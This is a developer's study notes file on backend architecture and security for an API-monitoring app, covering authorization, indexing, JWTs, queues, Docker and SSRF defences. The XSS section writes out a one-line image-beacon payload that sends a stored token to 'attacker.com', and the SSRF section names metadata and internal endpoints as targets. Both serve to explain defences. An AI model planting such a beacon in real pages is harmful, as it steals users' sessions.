# Important Notes & Key Concepts

This document records important architectural concepts, security principles, and backend interview topics learned during development.

---

## 1. Security: Defense in Depth (AuthN vs AuthZ & UUIDs)

### Authentication (AuthN) vs. Authorization (AuthZ)
* **Authentication (AuthN)**: *"Who are you?"*
  * Verifies user identity (e.g., verifying email + password, generating and validating JWT tokens).
* **Authorization (AuthZ)**: *"What are you allowed to access?"*
  * Verifies permissions (e.g., ensuring User A cannot read or modify User B's monitors or check logs).

---

### The Risk: IDOR / BOLA (Insecure Direct Object Reference / Broken Object Level Authorization)
* **What happens:** An authenticated user with a valid JWT token changes the ID parameter in an API request (e.g., from `GET /api/logs/105` to `GET /api/logs/104`) to view someone else's data.
* **Why it happens:** The backend endpoint authenticates the user, but fails to check if that user *owns* the requested record before returning it.

---

### The Defense-in-Depth Solution (Two-Layer Protection)

#### Layer 1: Strict SQL Authorization (Primary Defense)
Never trust user-supplied IDs alone. Always scope the database query by the authenticated user's ID extracted from the JWT token:

```sql
-- Secure query: joins URLs and filters by the authenticated user's ID
SELECT cl.* 
FROM check_logs cl
JOIN urls u ON cl.url_id = u.url_id
WHERE cl.check_id = :log_id 
  AND u.user_id = :authenticated_jwt_user_id;
```

#### Layer 2: Unguessable IDs / UUIDs (Secondary Defense)
* Instead of auto-incrementing sequential integers (`1, 2, 3...`), use random UUIDs (`e7b8c8d0-9a2b-4c3d-8f1e-...`).
* If a developer accidentally forgets an authorization check on a single endpoint, an attacker cannot easily guess, enumerate, or crawl other users' record IDs.

---

## 2. Database Indexing & B-Trees Under the Hood

### What an Index Actually Is
* When you run `CREATE INDEX`, the database creates a separate, sorted data structure on disk that stores pairs of:
  `[ Indexed Column Value(s) -> Disk Pointer to Real Row in Main Table ]`

### How B-Trees Handle Storage & Splits (Pages)
* The index is divided into small, fixed-size chunks called **Pages** (typically 4 KB or 8 KB).
* **In-Memory Shifts**: Because pages are small (~100-200 entries), shifting entries inside RAM takes nanoseconds.
* **Page Splits**: When a 4 KB page fills up, the database splits it into two half-full pages and adds a pointer in the parent node above them. The rest of the tree is untouched.

### Persistence (Disk vs. RAM)
* **Permanent on Disk**: The index files are saved permanently on the SSD/HDD (survives restarts; you never run `CREATE INDEX` twice).
* **RAM Cache (Buffer Pool)**: Hot index pages are cached in RAM for microsecond lookups.
* **Crash Safety (WAL)**: Write-Ahead Logs record changes on disk before RAM pages are modified.

### Query Execution Flow
* Query: `SELECT * FROM check_logs WHERE url_id = 1 ORDER BY checked_at DESC LIMIT 20;`
1. Database traverses the B-Tree root/branch nodes to locate the exact leaf page for `url_id = 1`.
2. Reads the top 20 pre-sorted row pointers.
3. Jumps directly to those 20 rows on disk in the main table.
4. Leaves the other 99.9% of unrelated table rows untouched ($O(\log N)$ search time).

---

## 3. JWT Internals: Encoding vs. Encryption vs. Signing

### Core Distinction
* **Encoding (Base64)**: Data format translation (e.g. JSON to URL-safe ASCII). **No secret key**. Anyone can decode and read the contents in plain text.
* **Encryption (e.g. AES)**: Scrambling data with a secret key so no unauthorized party can read it.
* **Signing (HMAC-SHA256)**: Creating a cryptographic signature using a secret key. The data is publicly readable, but **cannot be tampered with or altered**.

### The 3 Parts of a JWT
1. **Header (Base64)**: Metadata about algorithm (`{"alg": "HS256", "typ": "JWT"}`). Typically identical for all users.
2. **Payload (Base64)**: Custom user claims (e.g., `user_id`, `email`, `exp`). Anyone can read this; never store passwords or secrets here.
3. **Signature**: `HMAC_SHA256(Base64(Header) + "." + Base64(Payload), SECRET_KEY)`. Only the backend knows `SECRET_KEY`. Any change to payload breaks the signature match.


## 4. System Design Step
1. Architecture Pattern & Folder Layout (Where does code live?)
2. End-to-End Data Flow Diagrams (Step-by-step journey of each action)
3. Database Connection Pooling (How does Node.js talk to PostgreSQL?)
4. The Background Worker & Retry State Machine (How does timeout & retry work?)
5. Security & Threat Modeling (SSRF validator, Bcrypt, Parameterized SQL)
6. Error Handling Strategy & Graceful Shutdown

---

## 5. Express Error Handling & Middleware Function Arity

### How Express Identifies Error Middleware
* In JavaScript, functions have a `.length` property that returns the number of declared arguments.
* Express checks `fn.length`:
  * **3 Arguments `(req, res, next)`**: Standard middleware. Express runs it in sequential order.
  * **4 Arguments `(err, req, res, next)`**: Error-handling middleware. Express skips all normal middleware and jumps directly to this function whenever `next(err)` is called or an uncaught error is passed down.
* **Placement Rule**: The 4-argument error middleware must be declared **after** all route definitions (`app.use(router)`) at the very bottom of the Express application setup.

---

## 6. Process Signals & Graceful Teardown (`SIGINT` vs. `SIGTERM` vs. `SIGKILL`)

### Operating System Signals
* **`SIGINT` (Signal 2)**: Interrupt signal sent when pressing `Ctrl+C` in a terminal.
* **`SIGTERM` (Signal 15)**: Polite termination signal sent by container orchestrators (Docker, Kubernetes, AWS ECS, Heroku) during rolling deploys or scaling events.
* **`SIGKILL` (Signal 9)**: Uncatchable, immediate termination by the OS kernel (pulling the physical power plug). Cannot run cleanup code.

### Graceful Teardown Order
1. **Stop Listening**: `server.close()` stops accepting new HTTP requests on the port, while allowing existing active requests to finish responding.
2. **Clear Schedulers**: `clearInterval(timerId)` stops triggering new background tasks.
3. **Await In-Flight Work**: Wait for ongoing `Promise.allSettled` worker network calls and DB writes to complete.
4. **Drain Connection Pool**: `await pool.end()` cleanly closes all idle and active PostgreSQL client sockets, preventing dangling TCP connections on the database server.
5. **Exit Process**: `process.exit(0)`.

---

## 7. Scaling Background Workers: In-Memory vs. Distributed Queue

### Single-Instance Timer (`setInterval`)
* **When to use**: MVPs and single-server deployments with low task volume (< 1,000 tasks/cycle).
* **Failure mode when scaled**: If you run multiple server instances behind a load balancer, each server runs its own timer, causing identical URLs to be checked multiple times simultaneously.

### Distributed Job Queue (Redis + BullMQ)
* **When to use**: High volume (10k+ URLs) or multi-instance horizontally scaled worker clusters.
* **How it works**: A single producer pushes job IDs into a Redis queue. Multiple worker instances pull individual jobs atomically using Redis locks, guaranteeing each URL is checked exactly once per cycle across the entire fleet.

---

## 9. Frontend JWT Storage & Security: localStorage vs. httpOnly Cookies vs. In-Memory

### The Core Threat Model: XSS vs. CSRF

| Storage Mechanism | Vulnerable to XSS? | Vulnerable to CSRF? | Survives Page Refresh? | Implementation Complexity |
| :--- | :--- | :--- | :--- | :--- |
| **`localStorage` / `sessionStorage`** | ⚠️ **Yes** (Any JS can read `localStorage.getItem()`) | 🛡️ **No** (Must be manually added to headers) | Yes | Lowest (Simple Bearer headers) |
| **`httpOnly` Cookie** | 🛡️ **No** (JS cannot access cookie) | ⚠️ **Yes** (Browser auto-attaches cookie) | Yes | Medium (Requires `SameSite` & CORS credentials) |
| **In-Memory (React State) + Refresh Cookie** | 🛡️ **No** (Access token never touches disk) | 🛡️ **Protected** (Refresh endpoint uses CSRF checks) | Requires silent refresh on load | High (Industry standard for high-security apps) |

### Real-World Analogy
* **`localStorage` (Cash in your pocket)**: Easy to grab and spend anywhere, but if a pickpocket reaches in (XSS), it's gone immediately.
* **`httpOnly` Cookie (Company ID badge attached to your shirt)**: Nobody can take it off your shirt (no XSS theft), but whenever you walk through a door (a link clicked on any website), the door reads your badge and opens automatically unless you have a guard checking you intended to visit (CSRF protection).

### Common Interview Misconception: "Does CORS protect against XSS?"
* **Answer: NO.**
* **CORS (Cross-Origin Resource Sharing)**:
  * A browser policy that controls whether *other websites* (`evil.com`) can read HTTP responses from your API.
  * *Analogy*: A security guard at your building entrance checking outside visitors.
* **XSS (Cross-Site Scripting)**:
  * Malicious JavaScript executing *inside your own origin* (`app.com`).
  * Since the script runs directly inside your origin, it has full access to `localStorage.getItem('token')`.
  * To steal it, the attacker does not need CORS permissions; they can simply send an image beacon (`new Image().src = 'https://attacker.com/steal?token=' + token`).
  * *Analogy*: An impostor who is already inside your office sitting at your desk. The door guard cannot stop them from opening your desk drawer.

---

## 10. WebSockets vs. Webhooks vs. HTTP Polling (System Design Reference)

### Core Distinction & Comparison

| Concept | What It Is | Connection Lifecycle | Primary Direction | Best Use Case |
| :--- | :--- | :--- | :--- | :--- |
| **HTTP Polling** | Client repeatedly asks server: *"Any updates yet?"* | Opens and closes a standard HTTP connection every $N$ seconds | Client ➔ Server | Simple dashboards, low-frequency updates (e.g. every 15–60s) |
| **WebSocket** (`ws://`) | A continuous, persistent **two-way (bi-directional)** open pipe between Browser and Server | Single persistent TCP connection kept alive indefinitely | Client ⇄ Server | Real-time chat, collaborative docs, live stock tickers, sub-second telemetry |
| **Webhook** | An automated **HTTP POST callback** sent from Server A to Server B when an event occurs | One-off HTTP request triggered on demand | Server ➔ Server | Third-party alerts (Slack/Discord pings on downtime, Stripe payment receipts) |

### Real-World Analogy
* **HTTP Polling (Checking your physical mailbox every 5 minutes)**: You walk out to your mailbox every 5 minutes to see if a letter arrived. Most trips are empty (wasted effort), but it requires zero special setup.
* **WebSocket (An open phone call)**: You dial someone and leave the phone line open. Either person can speak instantly at any millisecond with zero dialing overhead.
* **Webhook (A text notification / pager message)**: You give the post office your phone number and say: *"Don't make me check the mailbox — send an SMS to my server whenever a parcel arrives."*

### How WebSockets Work Under the Hood: The HTTP 101 Handshake

```
Browser                                               Server
   │                                                     │
   │─── 1. HTTP GET (Headers: Upgrade: websocket) ──────►│
   │◄── 2. HTTP 101 Switching Protocols ─────────────────│
   │                                                     │
   │═════════════════ PERSISTENT TCP PIPE ═══════════════│
   │                                                     │
   │─── 3. Client sends raw frame ("Hello") ────────────►│ (No HTTP headers!)
   │◄── 4. Server pushes raw frame ("Ping complete: 200")│ (Server pushes instantly)
   │                                                     │
```

#### Minimal Code Example:

**Backend (Node.js using `ws`):**
```javascript
const { WebSocketServer } = require('ws');
const wss = new WebSocketServer({ port: 8080 });

wss.on('connection', (socket) => {
  console.log('Client connected!');
  
  // Send data to client anytime:
  socket.send(JSON.stringify({ type: 'STATUS', message: 'Connected to live stream' }));

  // Listen for messages from client:
  socket.on('message', (msg) => {
    console.log('Received from browser:', msg.toString());
  });
});
```

**Frontend (Native Browser JavaScript — zero npm libraries needed!):**
```javascript
const ws = new WebSocket('ws://localhost:8080');

ws.onopen = () => {
  ws.send(JSON.stringify({ action: 'SUBSCRIBE', monitorId: 1 }));
};

ws.onmessage = (event) => {
  const data = JSON.parse(event.data);
  console.log('Live update from server:', data);
};
```

---

## 11. API Endpoints & Request Extraction Reference
* For the full request extraction cheat-sheet (`req.body`, `req.params`, `req.user`, `req.query`) and endpoint summary tables, see [endpoints_cheat_sheet.md](file:///Users/sjw/Documents/API_monitor/endpoints_cheat_sheet.md).

---

## 12. Concurrency: Check-Then-Act Races & Pessimistic Locking (`FOR UPDATE`)

### The Check-Then-Act Race Condition (TOCTOU)
* **What happens:** Two rapid requests check a limit (e.g. `COUNT(*) < 2`), both observe count = 1 at the same time, and both proceed to insert, resulting in 3 records and bypassing the business quota.
* **Why application-level checks fail:** Node.js event loop interleaves async operations. While request 1 is waiting on DNS resolution or database I/O, request 2 reads the uncommitted state.

### The Fix: Pessimistic Locking with `SELECT ... FOR UPDATE`
1. **Explicit Client Connection:** Transactions (`BEGIN ... COMMIT`) must run on a single dedicated client checked out via `pool.connect()`, not via `pool.query()`.
2. **Locking the Parent Row:** When checking limits for a collection that could have 0 rows, you cannot lock the child table (`SELECT ... FROM urls FOR UPDATE` locks 0 rows). You must lock the parent record in `users`:
   ```sql
   SELECT user_id FROM users WHERE user_id = $1 FOR UPDATE;
   ```
   Any other transaction attempting to lock or update this user will block until the first transaction commits or rolls back.
3. **The Cardinal Rule of Database Transactions:**
   * **Never perform network calls (DNS lookups, HTTP requests) inside a database transaction.**
   * Network I/O takes hundreds of milliseconds, holding exclusive locks and exhausting the database connection pool (Connection Starvation). Always validate and resolve networks *before* opening the transaction.

---

## 13. SQL: Aggregations, GROUP BY, and JOIN Mechanics

### The Core Mental Model of `GROUP BY`
* **Without `GROUP BY`:** Aggregate functions (`COUNT`, `SUM`, `AVG`) collapse all matching rows across the entire table into a single overall scalar output.
* **With `GROUP BY column`:** SQL sorts the rows into independent piles (buckets) based on distinct values of that column. Aggregate calculations run separately for each pile, producing **1 output row per group**.
* **The Non-Aggregated Column Rule:** Any column present in the `SELECT` list that is not wrapped in an aggregate function *must* be included in the `GROUP BY` clause.

### Conditional Aggregations (`COUNT(CASE WHEN...)` vs `SUM`)
* `COUNT(expr)` increments only for non-null values.
* Pattern for percentages:
  ```sql
  COUNT(CASE WHEN is_healthy = true THEN 1 END) * 100.0 / COUNT(*)
  ```
  * Note the `100.0` (with decimal): prevents integer truncation in SQL engines that perform integer division by default.

### `INNER JOIN` vs. `LEFT JOIN` in Analytics
* **`INNER JOIN`**: Requires a match on **both** sides. If a URL was just added and has zero check logs in the time window, the URL row is completely eliminated from the result set.
* **`LEFT JOIN`**: Preserves all rows from the left table (`urls`). If no matching logs exist in `check_logs`, the joined columns contain `NULL`. Use `COALESCE(...)` to gracefully fall back to 0% or `NULL` instead of dropping the monitor from the UI.

---

## 14. Node.js Backend Concurrency: Uncontrolled vs. Batched vs. Sliding Pool

### The Pitfalls of Naive `Promise.all`
* Running `Promise.all(urls.map(...))` triggers every asynchronous task immediately.
* At scale ($N \ge 100$), this causes socket descriptor exhaustion (`EMFILE`), spikes event loop lag, and overwhelms network interfaces.

### Three Concurrency Models:

1. **Sequential (`for ... of await`)**:
   * One task finishes before the next begins.
   * Total time = $\sum t_i$. Too slow for high-volume background tasks.
2. **Fixed Chunking / Batching**:
   * Slices array into chunks of size $K$. Waits for `Promise.all(chunk)` before next chunk.
   * Bottleneck: If 1 URL in a chunk takes 10s and 9 URLs take 50ms, 9 worker slots sit idle for 9.95s waiting for the chunk to complete.
3. **Sliding Worker Pool (Optimal)**:
   * Launches $K$ workers running concurrent `while` loops against a shared atomic index cursor (`currentIndex++`).
   * As soon as any worker completes a task, it immediately picks up the next item without waiting for peers.
   * Guaranteed maximum utilization with bounded memory and socket usage.
   * Critical: `try/catch` must wrap the inner task inside the `while` loop so one failed task does not terminate the worker prematurely.

---

## 15. Database Maintenance: Data Retention & PostgreSQL Intervals

### The Necessity of Data Retention Policies
* High-frequency logging tables (`check_logs`) grow without bound if unchecked.
* Without a retention purge, table and index sizes swell, disk usage rises, backups become slow, and vacuuming degrades performance.

### The PostgreSQL `INTERVAL` Gotcha
* `INTERVAL` is a literal constructor in PostgreSQL grammar. Writing `INTERVAL $1` fails with `column "interval" does not exist`.
* **The safe parameterized pattern:**
  ```sql
  NOW() - ($1 * INTERVAL '1 day')
  ```
  Pass the integer `$1` (e.g. `7`), which is multiplied by the `1 day` interval unit.

### The Index Trade-off for Infrequent Batch Jobs
* Not every column in a `WHERE` clause needs an index.
* Indexes speed up reads (`SELECT`, `DELETE`) but **slow down every write (`INSERT`, `UPDATE`)**.
* For high-frequency inserts (every 5 minutes) and very low-frequency deletes (once every 24 hours), a fast sequential scan on a small/medium table is far more efficient than paying the write penalty on every single insert 24/7.

---

## 16. Architecture & Infrastructure: Nginx, Kubernetes, and Monolith vs. Microservices

### Nginx (The Front Door & Reverse Proxy)
* **Static File Serving:** Delivers static assets (`HTML`, `CSS`, `JS`, images) directly from disk at high speed without burdening Node's single-threaded event loop.
* **Reverse Proxy:** Directs incoming traffic based on URL paths (`/` $\rightarrow$ frontend files, `/api/*` $\rightarrow$ Express on port 3000).
* **SSL Termination:** Handles HTTPS/TLS encryption at the network boundary, passing decrypted internal HTTP traffic to the backend.

### Kubernetes (Fleet Orchestrator)
* Automated cluster management across multiple physical/cloud machines (nodes).
* Automates container restarts upon node failures, handles dynamic autoscaling (traffic surges), and executes rolling zero-downtime deployments.
* **Trade-off:** Massive operational complexity. Only justified when managing distributed clusters with dozens/hundreds of microservices.

### Monolith vs. Microservices
* **Modular Monolith:** All business domains (Auth, Monitors, Logs, Workers) reside in a single codebase, run in a single process, and share a relational database.
  * *Advantages:* Simple deployment, low network latency, direct SQL joins, transactional consistency (ACID), straightforward testing and debugging.
* **Microservices:** Splits each business domain into independent codebases, processes, and private databases.
  * *Trade-offs:* High operational overhead, network latency, distributed transaction complexity, network failure modes.

---

## 17. Containerization & Docker Compose Fundamentals

### Variable Interpolation vs. Container Runtime Injection
* **YAML Interpolation (`${VAR}`):** Evaluated **on the host machine** by the Docker CLI at parse time before any containers are built or launched. By default, it reads the root `.env` file where `docker-compose.yml` resides.
* **Container Injection (`env_file:` & `environment:`):** Pours environment variables directly into the Linux container's runtime process (`process.env`).
* **Precedence Rule:** An `environment:` block inside `docker-compose.yml` **always overrides** identical keys loaded from an `env_file:`. This allows services to safely share local `.env` files while Docker Compose overrides container-specific networking URLs (e.g. `postgres:5432` instead of `localhost:5432`).

### The PostgreSQL `initdb` Volume Gotcha
* `POSTGRES_USER`, `POSTGRES_PASSWORD`, and `POSTGRES_DB` environment variables are **only evaluated once**, during the initial creation of the database cluster when the volume is completely empty.
* If a container is stopped and restarted with a changed `POSTGRES_PASSWORD` in `.env`, PostgreSQL **will ignore the new password** and continue using the one stored in the persisted `postgres_data` volume.
* **To apply new credentials in local development:** You must tear down the container and destroy the volume:
  ```bash
  docker compose down -v
  docker compose up -d
  ```

### `.dockerignore` for Secrets Protection
* Docker build contexts (`COPY . .`) copy all files from the folder into the container image unless excluded.
* Leaving `.env` out of `.dockerignore` bakes secrets directly into the static layers of the Docker image, leaking credentials if the image is pushed to a container registry (e.g. Docker Hub, ECR).
* Always add `.env`, `*.env`, and `node_modules` to `.dockerignore`.

---

## 18. Message Queues & Distributed Background Workers (BullMQ + Redis)

### Why an In-Memory Queue Fails at Scale
* **Single Thread Contention:** Node.js executes on a single event loop. Running hundreds of simultaneous HTTP pings, DNS queries, and error payload parsing in-memory starves CPU time from user-facing HTTP requests (logins, dashboard queries).
* **Process Loss:** If the Node process restarts, crashes, or is deployed, any in-flight in-memory jobs are lost forever.
* **Multi-Instance Duplication:** In-memory state cannot cross process boundaries. If 3 backend replicas run behind a load balancer, each replica executes its own `setInterval` and pings every URL 3 times simultaneously.

### The Producer-Consumer Architecture
* **The Producer (`Queue.addBulk`):** Fast dispatchers that push lightweight job payloads (`{ urlId, originalUrl }`) into Redis in a single pipelined command (~2ms).
* **The Consumer (`Worker`):** Dedicated processor instances that continuously poll or block-wait on Redis for new jobs.
* **Controlled Concurrency:** BullMQ manages concurrency natively (e.g. `concurrency: 10`), pulling new jobs from Redis only as worker slots open up.

### Critical BullMQ Gotchas & Best Practices
1. **`maxRetriesPerRequest: null`:** BullMQ requires this setting on Redis connection options because BullMQ manages its own blocking commands (`BRPOPLPUSH`) and reconnection strategies.
2. **`removeOnComplete` & `removeOnFail`:** Redis is an in-memory store with limited RAM. Without setting `removeOnComplete: true` and capping `removeOnFail: 100`, Redis will hold every historical job payload indefinitely, eventually causing an Out-Of-Memory (`OOM`) crash.
3. **Graceful Shutdown & Jest Teardown:** BullMQ workers maintain persistent TCP connections. Always call `await worker.close()` and `await queue.close()` on server shutdown (`SIGINT`/`SIGTERM`) and test cleanup (`afterAll`) to prevent unhandled socket leaks (`TCPWRAP`).

---

## 19. Continuous Integration (CI) with GitHub Actions

### `npm ci` vs. `npm install` in CI/CD Pipelines
* **`npm install`:** Can loosely resolve dependency version ranges (`^` and `~`), and can silently mutate `package-lock.json`. It is non-deterministic across different machines.
* **`npm ci` (Clean Install):** Strictly requires an existing `package-lock.json`. It deletes `node_modules` and installs exact commit-locked versions. It is faster, fails loudly on package mismatches, and guarantees that the CI runner builds the exact same tree as the developer's laptop.

### Ephemeral Service Containers
* GitHub Actions provides a native `services:` block allowing workflows to spin up isolated, throwaway Docker containers (`postgres`, `redis`) alongside the runner.
* Healthchecks (`pg_isready`, `redis-cli ping`) ensure that background service daemons are fully initialized and listening on their ports before any test steps execute.

### CI as a Deployment Gatekeeper
* Continuous Deployment (CD) should **never deploy unverified commits**.
* In a robust SDLC, the deployment pipeline is triggered only when the upstream CI workflow status reports `conclusion == 'success'`.

---

## 20. Row Level Security (RLS) vs. Application-Level Authorization

### The Core Difference: Bank Teller vs. Smart Vault
* **Application-Level Authorization (Express / Rails / Spring)**: The user talks to an API server ("the Bank Teller"). The server checks the JWT, applies business rules, and issues scoped SQL queries (`WHERE user_id = $1`). The database only talks to the trusted server connection pool.
* **Row Level Security (RLS)**: The database itself ("the Smart Vault") checks the identity on every single row scan (`CREATE POLICY ...`).

### Why Supabase Warns About RLS
* Supabase includes **PostgREST**, an auto-generated HTTP REST API exposed to the internet.
* If a frontend connects *directly* to Supabase without a custom backend, RLS is mandatory to prevent unauthorized data access.
* In a **traditional 3-tier architecture** (Frontend $\rightarrow$ Express API $\rightarrow$ Database):
  1. The client browser connects to Express, not Supabase.
  2. The Express backend connects to Postgres via standard TCP pool (`DATABASE_URL`).
  3. Express handles AuthN & AuthZ with JWT middleware and parameterized SQL queries.
  4. RLS is not required, and Supabase's PostgREST linter warning can be safely acknowledged.

---

## 21. SSL Termination & Webhook Fundamentals

### SSL Termination (SSL Offloading)
* In modern cloud architectures (Render, AWS ALB, Cloudflare, Kubernetes Ingress), applications almost never manage SSL certificates (`https.createServer`) directly in Node.js.
* The public edge reverse proxy terminates TLS/HTTPS on port 443, handles certificate encryption/auto-renewal, and forwards decrypted plain HTTP internally to the Express application (e.g. port 10000 or 3000).
* **Benefits**: Frees up the Node.js event loop from expensive cryptographic handshakes and eliminates manual certificate management.

### Webhook Mental Model: The Reverse API
* **Standard API**: The client/user sends an HTTP request to our server (`GET /api/urls`).
* **Webhook**: When a critical event occurs (e.g. downtime), our server sends an outbound HTTP `POST` request to an external URL provided by the user (e.g. Discord, Slack, PagerDuty).
* **State Transition Alerting (Preventing Alert Storms)**:
  * Only trigger notifications when health status *transitions* (`UP` $\rightarrow$ `DOWN` = Incident, `DOWN` $\rightarrow$ `UP` = Recovery).
  * Do not fire alerts on repeated static states (e.g. repeated `DOWN` $\rightarrow$ `DOWN`), preventing alert fatigue.

---

## 22. React State (RAM) vs. LocalStorage (Disk) & 401 Session Eviction

### The Memory vs. Disk Mental Model
* **React State (`useState` / Context)** = **RAM (The Whiteboard in the Room)**:
  * Fast and reactive. Updating state immediately triggers component re-renders.
  * Ephemeral: Wiped completely on page reload (F5) or hard navigation (`window.location.href`).
* **`localStorage`** = **Disk (The Filing Cabinet in the Basement)**:
  * Persistent across page refreshes and browser restarts.
  * **Not Reactive**: React does NOT listen to changes in `localStorage`. If you delete a key from storage, running React components won't know unless explicitly told.

### Why Clearing Both Is Mandatory
* If you only clear `localStorage`: React state still holds `token`, so route guards like `ProtectedRoute` continue thinking the user is logged in.
* If you only clear React state: On the next page refresh, `AuthContext` reads the stale/dead token right back out of `localStorage` and logs the user back in.

### Handling 401s Outside React: The Interceptor Pattern
* Plain JavaScript functions (like `apiClient`) cannot invoke React hooks (`useNavigate`, `useAuth`).
* When an authenticated request (`token` present) returns `401 Unauthorized`:
  1. Purge persistent storage (`localStorage.removeItem('token')`, `localStorage.removeItem('user')`).
  2. Perform a hard browser navigation (`window.location.href = '/login'`).
  3. **Benefit**: Instantly tears down all existing React state, cancels running timers (such as telemetry polling intervals), and boots the SPA fresh on the login screen without dangling side effects.
* By checking if a `token` was included in the request, we avoid intercepting legitimate 401s on the unauthenticated login form (e.g. "Invalid credentials").

---

## 23. Server-Side Request Forgery (SSRF), DNS Rebinding, & Safe HTTP Redirection

### What is Server-Side Request Forgery (SSRF)?
* **The Vulnerability**: An attacker provides a URL (e.g., as an endpoint to monitor or as a webhook) that tricks the backend server into making HTTP requests to internal, non-routable, or cloud-metadata endpoints.
* **Dangerous Targets**:
  * Cloud Metadata (`169.254.169.254`): Exposes AWS/GCP IAM credentials, instance tokens, and cloud identity.
  * Local Infrastructure (`127.0.0.1:5432`, `127.0.0.1:6379`): Allows unauthenticated query execution on Postgres, Redis, or internal microservices.

### Why Registration-Time Validation Is Not Enough (DNS Rebinding / TOCTOU)
* **Time-of-Check to Time-of-Use (TOCTOU)**:
  1. At registration, `validator.com` points to `93.184.216.34` (passes public IP check).
  2. The attacker modifies DNS TTL to `0s` and updates the A-record to `127.0.0.1`.
  3. When the worker pings or sends an alert minutes later, it resolves to localhost and reaches the internal network.
* **The Fix**: Validate IP safety **both** at registration (fail-fast UX) and **right before every outbound fetch** (runtime defense).

### The Danger of Automatic Redirect Following (`redirect: 'follow'`)
* By default, `fetch(url)` follows HTTP `301/302` redirects up to 20 times.
* If `https://public-site.com` redirects to `http://169.254.169.254/latest/meta-data/`, the HTTP client blindly pivots into the cloud metadata endpoint.
* **The Solution (The Safe Redirect Follower)**:
  1. Set `redirect: 'manual'` in `fetch`.
  2. If status is `301`, `302`, `303`, `307`, or `308`, inspect the `Location` header.
  3. Resolve relative paths: `new URL(location, currentUrl).href`.
  4. **Run `isValidUrl()` on every intermediate hop** before dispatching the next request.
  5. Impose a strict redirect hop limit (e.g. 3 hops) to prevent redirect loops.
* **For Webhooks**: Set `redirect: 'error'` — alert receivers (Slack, Discord) never need to redirect to internal services.

---

## 24. Unbounded Queries, Error Masking, & Bcrypt CPU Bounds

### Unbounded Database Queries & Out-of-Memory (OOM) Crashes
* **The Antipattern**: Writing `SELECT * FROM logs WHERE url_id = $1 ORDER BY checked_at DESC` without a `LIMIT`.
* **Why it kills production systems**:
  - Tables that grow continuously (logs, metrics, chat messages, audit trails) will eventually store tens of thousands of rows.
  - Querying all rows forces the database into a large sequential scan, moves megabytes across the wire, and forces Node.js to deserialize and serialize huge arrays.
  - Just 2 or 3 concurrent requests fetching unbounded data can exhaust Node's heap memory and trigger a crash.
* **The Rule**: **Every** endpoint that queries time-series or unbounded tables must enforce a maximum limit:
  `LIMIT Math.min(Math.max(limit, 1), 100)`

### Error Masking (OWASP Information Disclosure)
* **Operational Errors (`4xx`)**: Errors caused by user input (bad password, missing field). Safe to return explicit explanations to the client.
* **System Errors (`500`)**: Errors caused by backend crashes (SQL syntax, Postgres constraints, Redis disconnects).
  - **Rule**: Never return `err.message` on a 500 error to the client. An attacker can use database error strings to discover table schemas and column names.
  - **Pattern**:
    ```javascript
    if (err.statusCode && err.statusCode < 500) {
        return res.status(err.statusCode).json({ error: err.message });
    }
    console.error('[Internal Error]', err); // Log internally for developers
    return res.status(500).json({ error: 'Internal Server Error' }); // Safe generic message for clients
    ```

### Bcrypt 72-Byte Truncation & CPU Denial-of-Service
* Bcrypt is deliberately computationally expensive (CPU-bound) using multiple rounds of Blowfish hashing.
* **The 72-Byte Boundary**: The Blowfish key schedule strictly limits input keys to **72 bytes**. Any bytes beyond 72 are silently discarded.
* **The Rule**: Always cap passwords at registration and login to a maximum of 72 characters.

---

## 25. Route Parameter Validation & Defense-in-Depth Hardening

### SQL Type Integrity vs. Route Parameter Validation
* **The Problem**: A route like `GET /api/urls/:id/logs` expects an integer ID. If a user or scanner sends `GET /api/urls/abc/logs`, passing `'abc'` to PostgreSQL causes:
  `ERROR: invalid input syntax for type integer: "abc"`
* **Why Parameter Validation Matters**:
  - Without pre-validation, the database transaction aborts and Express catches an unhandled error, returning a `500 Internal Server Error`.
  - To a monitoring system or security scanner, a 500 error looks like a server bug or crash, when in reality it was simply malformed client input (`400 Bad Request`).
  - **Best Practice**: Validate parameter types (integers, UUIDs) in the application controller/service layer *before* constructing the SQL query.

### Connection Pool Starvation & Route-Level Rate Limiting
* Express apps typically share a small PostgreSQL connection pool (e.g. `max: 10` connections).
* If an authenticated user or automated bot hammers data-heavy read endpoints (e.g. `/api/urls/:id/logs`) with concurrent requests, all 10 connections become saturated waiting on queries.
* This starves other users and halts background workers needing database connections.
* **The Fix**: Apply a secondary, general rate limiter (`apiLimiter`: e.g. 200 req/15 min) across all business routes, in addition to the strict brute-force limiter (`authLimiter`: 20 req/15 min) on login/registration.

---

## 26. Ephemeral Demo Sandboxes & Cascading Garbage Collection

### The Multi-Tenant Demo Problem: Shared vs. Ephemeral
* **Shared Demo Accounts**:
  - Simple to implement (seed one user `demo@example.com`).
  - **The Flaw**: Highly vulnerable to concurrency race conditions. If Recruiter A deletes all monitors or exhausts the 2-monitor quota, Recruiter B logs in 30 seconds later and experiences a broken or empty application.
* **Ephemeral Guest Sandboxes**:
  - Each demo login dynamically provisions an isolated user workspace with pre-seeded data.
  - Guarantees an pristine, reproducible first-impression experience for every evaluator without cross-talk or race conditions.

### Cascading Deletes (`ON DELETE CASCADE`) as Automated Cleanup
* Creating temporary users introduces the risk of unbounded database growth (table bloat) from abandoned demo accounts.
* When relational tables define `ON DELETE CASCADE` (`URLS` $\rightarrow$ `USERS`, `CHECK_LOGS` $\rightarrow$ `URLS`), cleaning up an entire user's subsystem reduces to a single query:
  ```sql
  DELETE FROM users 
  WHERE email LIKE 'guest_%@demo.local' 
    AND created_at < NOW() - INTERVAL '24 hours';
  ```
* PostgreSQL's foreign key engine automatically walks the dependency graph and deletes related monitors and check logs atomically, eliminating orphaned records and avoiding complex multi-table cleanup scripts.

---

## 27. Production VPS Deployment: Docker Firewall Bypasses & Network Hardening

### The Docker UFW / iptables Trap
* On Linux servers, administrators commonly rely on `ufw` (Uncomplicated Firewall) to block incoming traffic on unapproved ports.
* **The Gotcha**: When a Docker container publishes a port using `ports: ["3000:3000"]`, Docker injects `PREROUTING` NAT rules directly into the Linux kernel `iptables`.
* Because `PREROUTING` is evaluated **before** standard UFW filter chains, Docker exposes the container to the entire internet (`0.0.0.0`), **silently bypassing all UFW firewall rules**.
* **The Defense**: Always explicitly bind internal services to the loopback interface:
  ```yaml
  ports:
    - "127.0.0.1:4000:3000"
  ```
  This instructs the kernel to drop any incoming packets that did not originate from `localhost`, ensuring that all public requests must pass through Nginx where rate limiting, logging, and TLS termination occur.

### Internal Docker Bridge Networks vs. Port Publishing
* Microservices inside the same `docker-compose.yml` that share a bridge network:
  ```yaml
  networks:
    - api_monitor_network
  ```
  communicate using automatic internal DNS (e.g. `postgres:5432`, `redis:6379`).
